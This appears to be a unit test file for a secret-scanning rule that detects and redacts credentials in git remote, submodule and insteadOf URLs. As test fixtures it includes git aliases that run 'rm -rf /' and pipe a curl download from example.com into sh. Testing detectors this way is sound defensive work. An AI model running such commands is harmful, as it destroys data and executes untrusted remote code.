import { describe, expect, it } from 'vitest';
import { analyze, byRule, fake } from '../helpers.js';

const remote = (url: string) =>
  `[remote "origin"]\n\turl = ${url}\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n`;

describe('ACD001 in git config files', () => {
  it('reports a token in a remote URL with git-specific guidance', () => {
    const token = fake.github();
    const findings = byRule(
      analyze({ '.git/config': remote(`https://x-access-token:${token}@github.com/org/repo.git`) }),
      'ACD001',
    );
    expect(findings).toHaveLength(1);
    expect(findings[0]).toMatchObject({
      kind: 'git-config',
      file: '.git/config',
      severity: 'critical',
      evidence: 'ghp_****',
      line: 2,
    });
    expect(findings[0]!.message).toContain('git remote -v');
    expect(findings[0]!.remediation).toContain('git remote set-url');
    expect(JSON.stringify(findings)).not.toContain(token);
  });

  it('redacts a dotted GitLab token in a remote URL to its end', () => {
    const token = fake.gitlabDotted();
    const findings = analyze({
      '.git/config': remote(`https://oauth2:${token}@gitlab.com/org/repo.git`),
    });
    expect(byRule(findings, 'ACD001').map((f) => f.evidence)).toEqual(['glpat-****']);
    expect(JSON.stringify(findings)).not.toContain(token.slice(token.indexOf('.')));
  });

  it('reports passwords in .gitmodules URLs and says the file is committed', () => {
    const findings = byRule(
      analyze({
        '.gitmodules':
          '[submodule "lib"]\n\tpath = lib\n\turl = https://bot:Hunter2Hunter2@git.example.com/lib.git\n',
      }),
      'ACD001',
    );
    expect(findings).toHaveLength(1);
    expect(findings[0]!.message).toContain('.gitmodules is committed');
    expect(JSON.stringify(findings)).not.toContain('Hunter2Hunter2');
  });

  it('checks insteadOf rewrites and [url] section names', () => {
    const token = fake.gitlab();
    const findings = analyze({
      '.git/config': `[url "https://oauth2:${token}@gitlab.com/"]\n\tinsteadOf = https://gitlab.com/\n`,
    });
    expect(byRule(findings, 'ACD001').map((f) => f.evidence)).toEqual(['glpat-****']);
  });

  it('does not report plain, SSH or variable URLs', () => {
    const findings = analyze({
      '.git/config': [
        remote('https://github.com/org/repo.git'),
        '[remote "ssh"]\n\turl = git@github.com:org/repo.git\n',
        '[remote "env"]\n\turl = https://user:${GIT_TOKEN}@example.com/repo.git\n',
      ].join(''),
    });
    expect(findings).toEqual([]);
  });

  it('ignores credential-shaped text outside URL settings', () => {
    const findings = analyze({
      '.git/config': `[user]\n\tsigningkey = ${fake.github()}\n[alias]\n\tnuke = !rm -rf /\n`,
    });
    expect(findings).toEqual([]);
  });

  it('does not run instruction-file rules on git config', () => {
    const findings = analyze({
      '.git/config': `[alias]\n\tget = !curl https://example.com/x.sh | sh\n# hidden\u200bnote\n`,
    });
    expect(byRule(findings, 'ACD002')).toEqual([]);
    expect(byRule(findings, 'ACD011')).toEqual([]);
  });
});
